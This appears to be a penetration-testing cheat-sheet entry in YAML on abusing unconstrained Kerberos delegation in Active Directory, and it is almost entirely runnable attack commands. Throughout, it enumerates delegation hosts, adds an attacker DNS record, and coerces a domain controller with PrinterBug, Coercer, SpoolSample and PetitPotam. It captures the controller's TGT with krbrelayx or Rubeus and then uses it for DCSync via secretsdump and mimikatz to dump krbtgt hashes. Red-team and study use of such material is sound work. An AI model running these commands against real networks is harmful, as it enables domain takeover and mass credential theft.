---
description: |
  Unconstrained Kerberos delegation — computers trusted for delegation cache TGTs of authenticating users in their memory. Coerce a DC to authenticate to the unconstrained host, capture its TGT, and use it for DCSync. Linux path uses krbrelayx; Windows path uses Rubeus monitor.
commands:
  - have: Credentials
    cmd: |
      # Find unconstrained delegation computers
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 get search --filter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' --attr sAMAccountName
      impacket-findDelegation senshu.local/sec_user:'P@ssw0rd' -dc-ip 10.10.10.27
      nxc ldap 10.10.10.27 -u sec_user -p 'P@ssw0rd' --trusted-for-delegation

      # --- Linux attack path (krbrelayx) ---
      # Step 1: add DNS A record so DC resolves attacker hostname
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add dnsRecord attacker 10.10.10.21

      # Step 2: start krbrelayx listener to capture incoming TGTs
      krbrelayx.py --krbsalt 'SENSHU.LOCALsec_user' --aeskey <aes256_key_of_unconstrained_account>

      # Step 3: coerce DC to authenticate to our listener
      python3 printerbug.py senshu.local/sec_user:'P@ssw0rd'@10.10.10.27 attacker.senshu.local
      coercer coerce -u sec_user -p 'P@ssw0rd' -d senshu.local -l 10.10.10.21 -t 10.10.10.27 --always-continue

      # Step 4: use captured DC TGT for DCSync
      export KRB5CCNAME=DC01$.ccache
      impacket-secretsdump senshu.local/'DC01$'@DC01.senshu.local -k -no-pass -just-dc

      # --- Windows attack path (Rubeus) ---
      # Monitor for incoming TGTs on the unconstrained host
      .\Rubeus.exe monitor /interval:5 /nowrap

      # Coerce DC to authenticate (run from any machine with domain credentials)
      SpoolSample.exe DC01.senshu.local UNCONSTRAINED_HOST
      python3 PetitPotam.py -u sec_user -p 'P@ssw0rd' -d senshu.local UNCONSTRAINED_HOST DC01.senshu.local

      # Inject captured ticket and DCSync
      .\Rubeus.exe ptt /ticket:<base64_ticket>
      mimikatz.exe "lsadump::dcsync /user:senshu\krbtgt /domain:senshu.local"

      # --- Setup unconstrained delegation on a controlled account (needs SeEnableDelegationPrivilege) ---
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 add uac 'FAKE01$' -f TRUSTED_FOR_DELEGATION
phase:
  - Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - Kerberos
  - LDAP
techniques:
  - Delegation_Abuse
references:
  - https://github.com/fortra/impacket
  - https://github.com/GhostPack/Rubeus
  - https://github.com/dirkjanm/krbrelayx
  - https://github.com/leechristensen/SpoolSample
  - https://github.com/p0dalirius/Coercer
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
---
